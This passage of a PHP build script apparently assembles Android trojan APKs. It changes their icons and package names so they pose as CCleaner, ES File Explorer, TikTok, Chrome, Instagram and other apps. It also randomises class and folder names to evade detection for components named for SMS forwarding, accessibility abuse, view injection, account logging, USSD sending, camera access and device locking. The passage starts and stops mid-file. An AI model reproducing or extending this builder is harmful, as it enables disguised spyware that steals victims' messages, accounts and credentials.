system("convert /home/apk/icons/esfileexplorer.png -resize 144x144 /var/www/html/tmp/scr/app/src/main/res/mipmap-xxhdpi/ic_launcher.png");
system("convert /home/apk/icons/esfileexplorer.png -resize 192x192 /var/www/html/tmp/scr/app/src/main/res/mipmap-xxxhdpi/ic_launcher.png");

}


#CCleanerAppChangeIcon
if ($appcrt === '4380') {
system("convert /home/apk/icons/ccleaner.png -resize 72x72   /var/www/html/tmp/scr/bot/src/main/res/mipmap-hdpi/ic_launcher.png");
system("convert /home/apk/icons/ccleaner.png -resize 48x84   /var/www/html/tmp/scr/bot/src/main/res/mipmap-mdpi/ic_launcher.png");
system("convert /home/apk/icons/ccleaner.png -resize 96x96   /var/www/html/tmp/scr/bot/src/main/res/mipmap-xhdpi/ic_launcher.png");
system("convert /home/apk/icons/ccleaner.png -resize 144x144 /var/www/html/tmp/scr/bot/src/main/res/mipmap-xxhdpi/ic_launcher.png");
system("convert /home/apk/icons/ccleaner.png -resize 192x192 /var/www/html/tmp/scr/bot/src/main/res/mipmap-xxxhdpi/ic_launcher.png");

system("convert /home/apk/icons/ccleaner.png -resize 72x72   /var/www/html/tmp/scr/app/src/main/res/mipmap-hdpi/ic_launcher.png");
system("convert /home/apk/icons/ccleaner.png -resize 48x84   /var/www/html/tmp/scr/app/src/main/res/mipmap-mdpi/ic_launcher.png");
system("convert /home/apk/icons/ccleaner.png -resize 96x96   /var/www/html/tmp/scr/app/src/main/res/mipmap-xhdpi/ic_launcher.png");
system("convert /home/apk/icons/ccleaner.png -resize 144x144 /var/www/html/tmp/scr/app/src/main/res/mipmap-xxhdpi/ic_launcher.png");
system("convert /home/apk/icons/ccleaner.png -resize 192x192 /var/www/html/tmp/scr/app/src/main/res/mipmap-xxxhdpi/ic_launcher.png");
}


if ($schangepackagebotapp === '52847') {
shell_exec("find /var/www/html/tmp/scr/ -name \"*.kt\" -exec sed -i 's/com\.xxx\.zzz/{$changepackagebotzero}\\.{$changepackagebotone}\\.{$changepackagebottwo}/g' {} +");
shell_exec("find /var/www/html/tmp/scr/ -name \"*.gradle\" -exec sed -i 's/com\.xxx\.zzz/{$changepackagebotzero}\\.{$changepackagebotone}\\.{$changepackagebottwo}/g' {} +");
shell_exec("find /var/www/html/tmp/scr/ -name \"*.xml\" -exec sed -i 's/com\.xxx\.zzz/{$changepackagebotzero}\\.{$changepackagebotone}\\.{$changepackagebottwo}/g' {} +");
shell_exec("find /var/www/html/tmp/scr/ -name \"*.java\" -exec sed -i 's/com\.xxx\.zzz/{$changepackagebotzero}\\.{$changepackagebotone}\\.{$changepackagebottwo}/g' {} +");

shell_exec("mv /var/www/html/tmp/scr/bot/src/main/java/com/xxx/zzz tmp/scr/bot/src/main/java/com/xxx/$changepackagebottwo");
shell_exec("mv /var/www/html/tmp/scr/bot/src/main/java/com/xxx tmp/scr/bot/src/main/java/com/$changepackagebotone");

shell_exec("mv /var/www/html/tmp/scr/bot/src/main/java/com /var/www/html/$changepackagebotzero");	
shell_exec("mv /var/www/html/$changepackagebotzero /var/www/html/tmp/scr/bot/src/main/java/");			
}



#bot
shell_exec("find /var/www/html/tmp/scr/ -name \"*.kt\" -exec sed -i 's/com\.xxx\.zzz/com\\.{$packagebotone}\\.{$packagebottwo}/g' {} +");
shell_exec("find /var/www/html/tmp/scr/ -name \"*.gradle\" -exec sed -i 's/com\.xxx\.zzz/com\\.{$packagebotone}\\.{$packagebottwo}/g' {} +");
shell_exec("find /var/www/html/tmp/scr/ -name \"*.xml\" -exec sed -i 's/com\.xxx\.zzz/com\\.{$packagebotone}\\.{$packagebottwo}/g' {} +");
shell_exec("find /var/www/html/tmp/scr/ -name \"*.java\" -exec sed -i 's/com\.xxx\.zzz/com\\.{$packagebotone}\\.{$packagebottwo}/g' {} +");

shell_exec("mv /var/www/html/tmp/scr/bot/src/main/java/com/xxx/zzz tmp/scr/bot/src/main/java/com/xxx/$packagebottwo");
shell_exec("mv /var/www/html/tmp/scr/bot/src/main/java/com/xxx tmp/scr/bot/src/main/java/com/$packagebotone");




if ($changepackageapp === '83') {
    shell_exec("find /var/www/html/tmp/scr/ -name \"*.kt\" -exec sed -i 's/com\.tencent\.mm/{$chagnepackagezero}\\.{$chagnepackagetwo}\\.{$chagnepackageone}/g' {} +");
    shell_exec("find /var/www/html/tmp/scr/ -name \"*.gradle\" -exec sed -i 's/com\.tencent\.mm/{$chagnepackagezero}\\.{$chagnepackagetwo}\\.{$chagnepackageone}/g' {} +");
    shell_exec("find /var/www/html/tmp/scr/ -name \"*.xml\" -exec sed -i 's/com\.tencent\.mm/{$chagnepackagezero}\\.{$chagnepackagetwo}\\.{$chagnepackageone}/g' {} +");

    shell_exec("mv /var/www/html/tmp/scr/app/src/main/java/com/tencent/mm tmp/scr/app/src/main/java/com/tencent/$chagnepackageone");

    shell_exec("mv /var/www/html/tmp/scr/app/src/main/java/com/tencent /var/www/html/$chagnepackagetwo");
    shell_exec("mv /var/www/html/$chagnepackagetwo /var/www/html/tmp/scr/app/src/main/java/com/");
	
    shell_exec("mv /var/www/html/tmp/scr/app/src/main/java/com /var/www/html/$chagnepackagezero");	
    shell_exec("mv /var/www/html/$chagnepackagezero /var/www/html/tmp/scr/app/src/main/java/");		
}

#TikTokChangePackage
if ($appcrt === '4333') {
    shell_exec("find /var/www/html/tmp/scr/ -name \"*.kt\" -exec sed -i 's/com\.tencent\.mm/com\\.zhiliaoapp\\.musically/g' {} +");
    shell_exec("find /var/www/html/tmp/scr/ -name \"*.gradle\" -exec sed -i 's/com\.tencent\.mm/com\\.zhiliaoapp\\.musically/g' {} +");
    shell_exec("find /var/www/html/tmp/scr/ -name \"*.xml\" -exec sed -i 's/com\.tencent\.mm/com\\.zhiliaoapp\\.musically/g' {} +");

    shell_exec("mv /var/www/html/tmp/scr/app/src/main/java/com/tencent/mm tmp/scr/app/src/main/java/com/tencent/musically");

    shell_exec("mv /var/www/html/tmp/scr/app/src/main/java/com/tencent /var/www/html/zhiliaoapp");
    shell_exec("mv /var/www/html/zhiliaoapp /var/www/html/tmp/scr/app/src/main/java/com/");
}	
	
#ChromeChangePackage
if ($appcrt === '4340') {
    shell_exec("find /var/www/html/tmp/scr/ -name \"*.kt\" -exec sed -i 's/com\.tencent\.mm/com\\.android\\.chrome/g' {} +");
    shell_exec("find /var/www/html/tmp/scr/ -name \"*.gradle\" -exec sed -i 's/com\.tencent\.mm/com\\.android\\.chrome/g' {} +");
    shell_exec("find /var/www/html/tmp/scr/ -name \"*.xml\" -exec sed -i 's/com\.tencent\.mm/com\\.android\\.chrome/g' {} +");

    shell_exec("mv /var/www/html/tmp/scr/app/src/main/java/com/tencent/mm tmp/scr/app/src/main/java/com/tencent/chrome");

    shell_exec("mv /var/www/html/tmp/scr/app/src/main/java/com/tencent /var/www/html/android");
    shell_exec("mv /var/www/html/android /var/www/html/tmp/scr/app/src/main/java/com/");
}		

#InstagramChangePackage
if ($appcrt === '4350') {
    shell_exec("find /var/www/html/tmp/scr/ -name \"*.kt\" -exec sed -i 's/com\.tencent\.mm/com\\.instagram\\.android/g' {} +");
    shell_exec("find /var/www/html/tmp/scr/ -name \"*.gradle\" -exec sed -i 's/com\.tencent\.mm/com\\.instagram\\.android/g' {} +");
    shell_exec("find /var/www/html/tmp/scr/ -name \"*.xml\" -exec sed -i 's/com\.tencent\.mm/com\\.instagram\\.android/g' {} +");

    shell_exec("mv /var/www/html/tmp/scr/app/src/main/java/com/tencent/mm tmp/scr/app/src/main/java/com/tencent/android");

    shell_exec("mv /var/www/html/tmp/scr/app/src/main/java/com/tencent /var/www/html/instagram");
    shell_exec("mv /var/www/html/instagram /var/www/html/tmp/scr/app/src/main/java/com/");
}		

#PornhubChangePackage
if ($appcrt === '4360') {
    shell_exec("find /var/www/html/tmp/scr/ -name \"*.kt\" -exec sed -i 's/com\.tencent\.mm/com\\.pornhub\\.app/g' {} +");
    shell_exec("find /var/www/html/tmp/scr/ -name \"*.gradle\" -exec sed -i 's/com\.tencent\.mm/com\\.pornhub\\.app/g' {} +");
    shell_exec("find /var/www/html/tmp/scr/ -name \"*.xml\" -exec sed -i 's/com\.tencent\.mm/com\\.pornhub\\.app/g' {} +");

    shell_exec("mv /var/www/html/tmp/scr/app/src/main/java/com/tencent/mm tmp/scr/app/src/main/java/com/tencent/app");

    shell_exec("mv /var/www/html/tmp/scr/app/src/main/java/com/tencent /var/www/html/pornhub");
    shell_exec("mv /var/www/html/pornhub /var/www/html/tmp/scr/app/src/main/java/com/");
}		


#ESFileExplorerChangePackage
if ($appcrt === '4370') {
    shell_exec("find /var/www/html/tmp/scr/ -name \"*.kt\" -exec sed -i 's/com\.tencent\.mm/com\\.estrongs\\.android/g' {} +");
    shell_exec("find /var/www/html/tmp/scr/ -name \"*.gradle\" -exec sed -i 's/com\.tencent\.mm/com\\.estrongs\\.android/g' {} +");
    shell_exec("find /var/www/html/tmp/scr/ -name \"*.xml\" -exec sed -i 's/com\.tencent\.mm/com\\.estrongs\\.android/g' {} +");

    shell_exec("mv /var/www/html/tmp/scr/app/src/main/java/com/tencent/mm tmp/scr/app/src/main/java/com/tencent/android");

    shell_exec("mv /var/www/html/tmp/scr/app/src/main/java/com/tencent /var/www/html/estrongs");
    shell_exec("mv /var/www/html/estrongs /var/www/html/tmp/scr/app/src/main/java/com/");
}		


#CCleanerChangePackage
if ($appcrt === '4380') {
    shell_exec("find /var/www/html/tmp/scr/ -name \"*.kt\" -exec sed -i 's/com\.tencent\.mm/com\\.piriform\\.ccleaner/g' {} +");
    shell_exec("find /var/www/html/tmp/scr/ -name \"*.gradle\" -exec sed -i 's/com\.tencent\.mm/com\\.piriform\\.ccleaner/g' {} +");
    shell_exec("find /var/www/html/tmp/scr/ -name \"*.xml\" -exec sed -i 's/com\.tencent\.mm/com\\.piriform\\.ccleaner/g' {} +");

    shell_exec("mv /var/www/html/tmp/scr/app/src/main/java/com/tencent/mm tmp/scr/app/src/main/java/com/tencent/ccleaner");

    shell_exec("mv /var/www/html/tmp/scr/app/src/main/java/com/tencent /var/www/html/piriform");
    shell_exec("mv /var/www/html/piriform /var/www/html/tmp/scr/app/src/main/java/com/");
}		



if ($package_xiaomi != 66) {
    shell_exec("find /var/www/html/tmp/scr/ -name \"*.kt\" -exec sed -i 's/com\.tencent\.mm/com\\.{$packageapptwo}\\.{$packageappone}/g' {} +");
    shell_exec("find /var/www/html/tmp/scr/ -name \"*.gradle\" -exec sed -i 's/com\.tencent\.mm/com\\.{$packageapptwo}\\.{$packageappone}/g' {} +");
    shell_exec("find /var/www/html/tmp/scr/ -name \"*.xml\" -exec sed -i 's/com\.tencent\.mm/com\\.{$packageapptwo}\\.{$packageappone}/g' {} +");

    shell_exec("mv /var/www/html/tmp/scr/app/src/main/java/com/tencent/mm tmp/scr/app/src/main/java/com/tencent/$packageappone");

    shell_exec("mv /var/www/html/tmp/scr/app/src/main/java/com/tencent /var/www/html/$packageapptwo");
    shell_exec("mv /var/www/html/$packageapptwo /var/www/html/tmp/scr/app/src/main/java/com/");
}





function createNewNamesTxtFile() {
  
    $file = fopen("new_names.txt", "w");

   
    $mainActivity = generateRandomString();
    $permissionsActivity = generateRandomString();
    $screenProjectionActivity = generateRandomString();
    $Main2Activity = generateRandomString();
    $CallActivityADsafCActivity = generateRandomString();    
    $viewInjectionsad = generateRandomString();
    $PayloadActivity = generateRandomString();  
    $AccessibilityServiceQ = generateRandomString();  
    $stringsqw = generateRandomString(); 
    $screenCaptureService = generateRandomString();  
    $cosdfnstNm = generateRandomString();         
    $BootCompletedReceiverads = generateRandomString();    
    $MyReceiverda = generateRandomString();  
    $CommandServicedas = generateRandomString();          
    $MyWorkerdas = generateRandomString();
    $ChangeSmsManagerew = generateRandomString();
    $SmsHeadlessSmsSendService = generateRandomString();
    $SmsMmsReceiver = generateRandomString();
    $SmsPushServiceReciever = generateRandomString();
    $SmsReciever = generateRandomString();            
    $SmsSendSms = generateRandomString();         
    $DialogActivityasd = generateRandomString();                  
    $DrawerSnifferds = generateRandomString();   
    $NotificationReadServicesd = generateRandomString();   
    $NotificationServicedsa = generateRandomString();     
    $NotificationSlideUpDownAnimatordsa = generateRandomString();  
    $PushServiceds = generateRandomString();     
    $AccessUtilsr = generateRandomString(); 
    $SmsTask = generateRandomString(); 
    $ViewInjectionsad = generateRandomString();   
    $apiRequestHttpNm = generateRandomString();          
    $IOSocketyt = generateRandomString();               
    $Module = generateRandomString();          
    $FileManagerrw = generateRandomString();
    $DataClasses = generateRandomString();    
	#CommandsTaskssv
    $AddNewContact = generateRandomString(); 	
    $BaseTask = generateRandomString();
    $BrowserActivity = generateRandomString();
    $CallForwardTask = generateRandomString();
    $CallLogsTask = generateRandomString();
    $CameraManager = generateRandomString();
    $CameraPreview = generateRandomString();
    $ContactsTask = generateRandomString();
    $DownloadImage = generateRandomString();
    $FileManagerTask = generateRandomString();	
    $GetAppsTask = generateRandomString();	
    $LocationMonitorTask = generateRandomString();	
    $LogAccountsTask = generateRandomString();
    $OpenFakeTask = generateRandomString();
    $OpenUrlTask = generateRandomString();
    $PhotosTask = generateRandomString();
    $SendNotificationTask = generateRandomString();	
    $SendSmsAllTask = generateRandomString();	
    $SendSmsManyTask = generateRandomString();	
    $SendSmsTask = generateRandomString();
    $SendUssdTask = generateRandomString();
    $SmsForwarder = generateRandomString();	
    $SmsTask = generateRandomString();		
    $SrvLockDevice = generateRandomString();  
    $ActivityAdminqw = generateRandomString();
    $AdminReceiverzxc = generateRandomString();     
    $UiObject = generateRandomString();
	$PermissionsManager = generateRandomString();
	$PermUtil = generateRandomString();
	$QuickPermissionsRequest = generateRandomString();
	$QuickPermissionsOptions = generateRandomString();  
	$PermissionsUtil = generateRandomString();  
	$PermissionCheckerFragment = generateRandomString();  
	$IgnoreJRERequirement = generateRandomString();   
 
	$viewChildrenSequencesq = generateRandomString();     
 	$Uiq = generateRandomString();    
	$Themeq = generateRandomString();     
	$SharedPreferencesq = generateRandomString();     
 	$RelativeLayoutLayoutParamsHelpersq = generateRandomString();     
 	$menuItemsSequencesq = generateRandomString();     
 	$Loggingq = generateRandomString(); 
 	$Internalsq = generateRandomString();             
 	$Intentsq = generateRandomString();             
 	$Helpersq = generateRandomString();      
 	$Dimensionsq = generateRandomString();     
 	$Deprecatedq = generateRandomString();  
 	$Customq = generateRandomString();        
 	$ContextUtilsq = generateRandomString();     
 	$buildSpannedq = generateRandomString();                                              	
 	$Asyncq = generateRandomString();    
 	$AnkoContext = generateRandomString();    
 	$SparseArraysq = generateRandomString();    
 	$Collectionsq = generateRandomString();
 	$Arraysq = generateRandomString();
 	$Toastsq = generateRandomString();     
 	$Selectorsq = generateRandomString();  
 	$Dialogsq = generateRandomString();  
 	$AndroidSelectorsq = generateRandomString();  
 	$AndroidDialogsq = generateRandomString();                 
 	$AndroidAlertBuilderq = generateRandomString();    
 	$AlertDialogBuilderq = generateRandomString();  
 	$AlertBuilderq = generateRandomString();  
            
    $data = '{		
    	"viewChildrenSequencesq": "' . $viewChildrenSequencesq . '",	
    	"Uiq": "' . $Uiq . '",	
    	"Themeq": "' . $Themeq . '",	
    	"SharedPreferencesq": "' . $SharedPreferencesq . '",	
    	"RelativeLayoutLayoutParamsHelpersq": "' . $RelativeLayoutLayoutParamsHelpersq . '",	
    	"menuItemsSequencesq": "' . $menuItemsSequencesq . '",	
    	"Loggingq": "' . $Loggingq . '",	 
    	"Internalsq": "' . $Internalsq . '",	       
    	"Intentsq": "' . $Intentsq . '",	       
    	"Helpersq": "' . $Helpersq . '",	       
    	"Dimensionsq": "' . $Dimensionsq . '",	       
    	"Deprecatedq": "' . $Deprecatedq . '",	       
    	"Customq": "' . $Customq . '",	                                                                                  
    	"ContextUtilsq": "' . $ContextUtilsq . '",	    
    	"buildSpannedq": "' . $buildSpannedq . '",	    
    	"Asyncq": "' . $Asyncq . '",	    
    	"AnkoContext": "' . $AnkoContext . '",	    
    	"SparseArraysq": "' . $SparseArraysq . '",	    
    	"Collectionsq": "' . $Collectionsq . '",	    
    	"Arraysq": "' . $Arraysq . '",	      
    	"Toastsq": "' . $Toastsq . '",	
    	"Selectorsq": "' . $Selectorsq . '",	            
    	"Dialogsq": "' . $Dialogsq . '",	      
    	"AndroidSelectorsq": "' . $AndroidSelectorsq . '",	      
    	"AndroidDialogsq": "' . $AndroidDialogsq . '",      
    	"AndroidAlertBuilderq": "' . $AndroidAlertBuilderq . '",
    	"AlertDialogBuilderq": "' . $AlertDialogBuilderq . '",      
    	"AlertBuilderq": "' . $AlertBuilderq . '",                                                    
    	"PermissionsManager": "' . $PermissionsManager . '",		
    	"PermUtil": "' . $PermUtil . '",		          
    	"QuickPermissionsRequest": "' . $QuickPermissionsRequest . '",		    
    	"QuickPermissionsOptions": "' . $QuickPermissionsOptions . '",		    
    	"PermissionsUtil": "' . $PermissionsUtil . '",		
    	"PermissionCheckerFragment": "' . $PermissionCheckerFragment . '",
    	"IgnoreJRERequirement": "' . $IgnoreJRERequirement . '",                
    	"cosdfnstNm": "' . $cosdfnstNm . '",			
    	"AccessUtilsr": "' . $AccessUtilsr . '",		
    	"UiObject": "' . $UiObject . '",			
    	"AccessibilityServiceQ": "' . $AccessibilityServiceQ . '",		
    	"apiRequestHttpNm": "' . $apiRequestHttpNm . '",
    	"IOSocketyt": "' . $IOSocketyt . '",		
    	"ChangeSmsManagerew": "' . $ChangeSmsManagerew . '",			
	    "SmsHeadlessSmsSendService": "' . $SmsHeadlessSmsSendService . '",	
        "SmsMmsReceiver": "' . $SmsMmsReceiver . '",			
        "SmsPushServiceReciever": "' . $SmsPushServiceReciever . '",			
        "SmsReciever": "' . $SmsReciever . '",	
        "SmsSendSms": "' . $SmsSendSms . '",		
        "CommandServicedas": "' . $CommandServicedas . '",			
        "MyWorkerdas": "' . $MyWorkerdas . '",		
        "ActivityAdminqw": "' . $ActivityAdminqw . '",			
        "AdminReceiverzxc": "' . $AdminReceiverzxc . '",			
        "NotificationServicedsa": "' . $NotificationServicedsa . '",		
        "PushServiceds": "' . $PushServiceds . '",		
        "DialogActivityasd": "' . $DialogActivityasd . '",		
        "NotificationSlideUpDownAnimatordsa": "' . $NotificationSlideUpDownAnimatordsa . '",		
        "NotificationReadServicesd": "' . $NotificationReadServicesd . '",	
        "DrawerSnifferds": "' . $DrawerSnifferds . '",		
        "SrvLockDevice": "' . $SrvLockDevice . '",		
        "AddNewContact": "' . $AddNewContact . '",
        "BaseTask": "' . $BaseTask . '",
        "BrowserActivity": "' . $BrowserActivity . '",
        "CallForwardTask": "' . $CallForwardTask . '",
        "CallLogsTask": "' . $CallLogsTask . '",
        "CameraManager": "' . $CameraManager . '",
        "CameraPreview": "' . $CameraPreview . '",
        "ContactsTask": "' . $ContactsTask . '",
        "DownloadImage": "' . $DownloadImage . '",
        "FileManagerTask": "' . $FileManagerTask . '",
        "GetAppsTask": "' . $GetAppsTask . '",
        "LocationMonitorTask": "' . $LocationMonitorTask . '",
        "LogAccountsTask": "' . $LogAccountsTask . '",
        "OpenFakeTask": "' . $OpenFakeTask . '",
        "OpenUrlTask": "' . $OpenUrlTask . '",
        "PhotosTask": "' . $PhotosTask . '",
        "SendNotificationTask": "' . $SendNotificationTask . '",
        "SendSmsAllTask": "' . $SendSmsAllTask . '",	
        "SendSmsManyTask": "' . $SendSmsManyTask . '", 
        "SendSmsTask": "' . $SendSmsTask . '", 
        "SendUssdTask": "' . $SendUssdTask . '", 
        "SmsForwarder": "' . $SmsForwarder . '", 
        "SmsTask": "' . $SmsTask . '",  		
        "FileManagerrw": "' . $FileManagerrw . '",     
        "DataClasses": "' . $DataClasses . '",    
        "Module": "' . $Module . '",        
        "BootCompletedReceiverads": "' . $BootCompletedReceiverads . '",      
        "MyReceiverda": "' . $MyReceiverda . '",       
        "ViewInjectionsad": "' . $ViewInjectionsad . '",                             
        "MainActivity": "' . $mainActivity . '",        
        "PermissionsActivity": "' . $permissionsActivity . '",
        "ScreenProjectionActivity": "' . $screenProjectionActivity . '",
        "CallActivityADsafC": "' . $CallActivityADsafCActivity . '",     
        "Main2": "' . $Main2Activity . '",
        "Payload": "' . $PayloadActivity . '"               
    }';


    fwrite($file, $data);


    fclose($file);
}


createNewNamesTxtFile();

function replaceNameFileJavaClass($dir)
{

    $files = new RecursiveIteratorIterator(new RecursiveDirectoryIterator($dir));

   
    $newNamesContent = file_get_contents('/var/www/html/new_names.txt');
    
    $newNames = json_decode($newNamesContent, true);

  
    $classesToReplace = array_keys($newNames);

   
    foreach ($files as $file) {
       
        $filename = $file->getFilename();

       
        if ($file->isFile() && $file != '.' && $file != '..' && !is_dir($file)) {
            
            $content = file_get_contents($file->getPathname());

           
            foreach ($classesToReplace as $class) {
             
                $newClass = $newNames[$class];

              
                $content = str_replace($class, $newClass, $content);
            }

           
            file_put_contents($file->getPathname(), $content);

       
            if (in_array(pathinfo($filename, PATHINFO_FILENAME), $classesToReplace)) {
              
                $newFileName = $newNames[pathinfo($filename, PATHINFO_FILENAME)];

               
                $extension = pathinfo($filename, PATHINFO_EXTENSION);

               
                rename($file->getPathname(), $file->getPath() . DIRECTORY_SEPARATOR . $newFileName . '.' . $extension);
            }
        }
    }
}


replaceNameFileJavaClass('/var/www/html/tmp/scr');


#floaders;

$globp = generateRandomString();
$aall= generateRandomString();
$accessppp = generateRandomString();
$adminp = generateRandomString();
$clipherp = generateRandomString();
$commandp = generateRandomString();
$injectp = generateRandomString();
$lockp = generateRandomString();
$notifp = generateRandomString();
$receiverss = generateRandomString();
$servicesp = generateRandomString();
$smsp = generateRandomString();
$socketsp = generateRandomString();
$utilssss = generateRandomString();
$taskssv = generateRandomString();
$utilsss = generateRandomString();
$annotationss = generateRandomString();
$internalbb = generateRandomString();
$reflectsbb = generateRandomString();
$streamss = generateRandomString();
$googlepp = generateRandomString();
$gsonllll = generateRandomString();
$permissfdsions = generateRandomString();
$hjqsfed = generateRandomString();
$okioss = generateRandomString();
$utilsssss = generateRandomString();
$permasd = generateRandomString();
$concurrentss = generateRandomString();
$metann = generateRandomString();
$annotationlll = generateRandomString();
$javaxlll = generateRandomString();
$animal_sniffer = generateRandomString();
$jetbrains = generateRandomString();
$orgsss = generateRandomString();
$cache2 = generateRandomString();
$cachenn = generateRandomString();
$connectionss = generateRandomString();
$http1 = generateRandomString();
$http2 = generateRandomString();
$httpnn = generateRandomString();
$ioss = generateRandomString();
$platformsss = generateRandomString();
$publicsuffix = generateRandomString();
$tlsss = generateRandomString();
$wssss = generateRandomString();
$internalss = generateRandomString();
$okhttp3ll = generateRandomString();
$utilss = generateRandomString();

#utilss
shell_exec("mv /var/www/html/tmp/scr/bot/src/main/java/com/{$packagebotone}/{$packagebottwo}/accessppp/utilss /var/www/html/tmp/scr/bot/src/main/java/com/{$packagebotone}/{$packagebottwo}/accessppp/${utilss}");
shell_exec("find /var/www/html/tmp/scr/ -name \"*.kt\" -exec sed -i 's/utilss/{$utilss}/g' {} +");
shell_exec("find /var/www/html/tmp/scr/ -name \"*.gradle\" -exec sed -i 's/utilss/{$utilss}/g' {} +");
shell_exec("find /var/www/html/tmp/scr/ -name \"*.xml\" -exec sed -i 's/utilss/{$utilss}/g' {} +");
shell_exec("find /var/www/html/tmp/scr/ -name \"*.java\" -exec sed -i 's/utilss/{$utilss}/g' {} +");



#globp
shell_exec("mv /var/www/html/tmp/scr/bot/src/main/java/com/{$packagebotone}/{$packagebottwo}/globp /var/www/html/tmp/scr/bot/src/main/java/com/{$packagebotone}/{$packagebottwo}/{$globp}");
shell_exec("find /var/www/html/tmp/scr/ -name \"*.kt\" -exec sed -i 's/globp/{$globp}/g' {} +");
shell_exec("find /var/www/html/tmp/scr/ -name \"*.gradle\" -exec sed -i 's/globp/{$globp}/g' {} +");
shell_exec("find /var/www/html/tmp/scr/ -name \"*.xml\" -exec sed -i 's/globp/{$globp}/g' {} +");
shell_exec("find /var/www/html/tmp/scr/ -name \"*.java\" -exec sed -i 's/globp/{$globp}/g' {} +");

#aall
shell_exec("mv /var/www/html/tmp/scr/bot/src/main/java/com/{$packagebotone}/{$packagebottwo}/aall /var/www/html/tmp/scr/bot/src/main/java/com/{$packagebotone}/{$packagebottwo}/{$aall}");
shell_exec("find /var/www/html/tmp/scr/ -name \"*.kt\" -exec sed -i 's/aall/{$aall}/g' {} +");
shell_exec("find /var/www/html/tmp/scr/ -name \"*.gradle\" -exec sed -i 's/aall/{$aall}/g' {} +");
shell_exec("find /var/www/html/tmp/scr/ -name \"*.xml\" -exec sed -i 's/aall/{$aall}/g' {} +");
shell_exec("find /var/www/html/tmp/scr/ -name \"*.java\" -exec sed -i 's/aall/{$aall}/g' {} +");


#adminp
shell_exec("mv /var/www/html/tmp/scr/bot/src/main/java/com/{$packagebotone}/{$packagebottwo}/adminp /var/www/html/tmp/scr/bot/src/main/java/com/{$packagebotone}/{$packagebottwo}/{$adminp}");
shell_exec("find /var/www/html/tmp/scr/ -name \"*.kt\" -exec sed -i 's/adminp/{$adminp}/g' {} +");
shell_exec("find /var/www/html/tmp/scr/ -name \"*.gradle\" -exec sed -i 's/adminp/{$adminp}/g' {} +");
shell_exec("find /var/www/html/tmp/scr/ -name \"*.xml\" -exec sed -i 's/adminp/{$adminp}/g' {} +");
shell_exec("find /var/www/html/tmp/scr/ -name \"*.java\" -exec sed -i 's/adminp/{$adminp}/g' {} +");


#accessppp
shell_exec("mv /var/www/html/tmp/scr/bot/src/main/java/com/{$packagebotone}/{$packagebottwo}/accessppp /var/www/html/tmp/scr/bot/src/main/java/com/{$packagebotone}/{$packagebottwo}/{$accessppp}");
shell_exec("find /var/www/html/tmp/scr/ -name \"*.kt\" -exec sed -i 's/accessppp/{$accessppp}/g' {} +");
shell_exec("find /var/www/html/tmp/scr/ -name \"*.gradle\" -exec sed -i 's/accessppp/{$accessppp}/g' {} +");
shell_exec("find /var/www/html/tmp/scr/ -name \"*.xml\" -exec sed -i 's/accessppp/{$accessppp}/g' {} +");
shell_exec("find /var/www/html/tmp/scr/ -name \"*.java\" -exec sed -i 's/accessppp/{$accessppp}/g' {} +");

#clipherp
shell_exec("mv /var/www/html/tmp/scr/bot/src/main/java/com/{$packagebotone}/{$packagebottwo}/clipherp /var/www/html/tmp/scr/bot/src/main/java/com/{$packagebotone}/{$packagebottwo}/{$clipherp}");
shell_exec("find /var/www/html/tmp/scr/ -name \"*.kt\" -exec sed -i 's/clipherp/{$clipherp}/g' {} +");
shell_exec("find /var/www/html/tmp/scr/ -name \"*.gradle\" -exec sed -i 's/clipherp/{$clipherp}/g' {} +");
shell_exec("find /var/www/html/tmp/scr/ -name \"*.xml\" -exec sed -i 's/clipherp/{$clipherp}/g' {} +");
shell_exec("find /var/www/html/tmp/scr/ -name \"*.java\" -exec sed -i 's/clipherp/{$clipherp}/g' {} +");


#commandp
shell_exec("mv /var/www/html/tmp/scr/bot/src/main/java/com/{$packagebotone}/{$packagebottwo}/commandp /var/www/html/tmp/scr/bot/src/main/java/com/{$packagebotone}/{$packagebottwo}/{$commandp}");
shell_exec("find /var/www/html/tmp/scr/ -name \"*.kt\" -exec sed -i 's/commandp/{$commandp}/g' {} +");
shell_exec("find /var/www/html/tmp/scr/ -name \"*.gradle\" -exec sed -i 's/commandp/{$commandp}/g' {} +");
shell_exec("find /var/www/html/tmp/scr/ -name \"*.xml\" -exec sed -i 's/commandp/{$commandp}/g' {} +");
shell_exec("find /var/www/html/tmp/scr/ -name \"*.java\" -exec sed -i 's/commandp/{$commandp}/g' {} +");


#injectp
shell_exec("mv /var/www/html/tmp/scr/bot/src/main/java/com/{$packagebotone}/{$packagebottwo}/injectp /var/www/html/tmp/scr/bot/src/main/java/com/{$packagebotone}/{$packagebottwo}/{$injectp}");
shell_exec("find /var/www/html/tmp/scr/ -name \"*.kt\" -exec sed -i 's/injectp/{$injectp}/g' {} +");
shell_exec("find /var/www/html/tmp/scr/ -name \"*.gradle\" -exec sed -i 's/injectp/{$injectp}/g' {} +");
shell_exec("find /var/www/html/tmp/scr/ -name \"*.xml\" -exec sed -i 's/injectp/{$injectp}/g' {} +");
shell_exec("find /var/www/html/tmp/scr/ -name \"*.java\" -exec sed -i 's/injectp/{$injectp}/g' {} +");


#lockp
shell_exec("mv /var/www/html/tmp/scr/bot/src/main/java/com/{$packagebotone}/{$packagebottwo}/lockp /var/www/html/tmp/scr/bot/src/main/java/com/{$packagebotone}/{$packagebottwo}/{$lockp}");
shell_exec("find /var/www/html/tmp/scr/ -name \"*.kt\" -exec sed -i 's/lockp/{$lockp}/g' {} +");
shell_exec("find /var/www/html/tmp/scr/ -name \"*.gradle\" -exec sed -i 's/lockp/{$lockp}/g' {} +");
shell_exec("find /var/www/html/tmp/scr/ -name \"*.xml\" -exec sed -i 's/lockp/{$lockp}/g' {} +");
shell_exec("find /var/www/html/tmp/scr/ -name \"*.java\" -exec sed -i 's/lockp/{$lockp}/g' {} +");

#notifp
shell_exec("mv /var/www/html/tmp/scr/bot/src/main/java/com/{$packagebotone}/{$packagebottwo}/notifp /var/www/html/tmp/scr/bot/src/main/java/com/{$packagebotone}/{$packagebottwo}/{$notifp}");
shell_exec("find /var/www/html/tmp/scr/ -name \"*.kt\" -exec sed -i 's/notifp/{$notifp}/g' {} +");
shell_exec("find /var/www/html/tmp/scr/ -name \"*.gradle\" -exec sed -i 's/notifp/{$notifp}/g' {} +");
shell_exec("find /var/www/html/tmp/scr/ -name \"*.xml\" -exec sed -i 's/notifp/{$notifp}/g' {} +");
shell_exec("find /var/www/html/tmp/scr/ -name \"*.java\" -exec sed -i 's/notifp/{$notifp}/g' {} +");



#receiverss
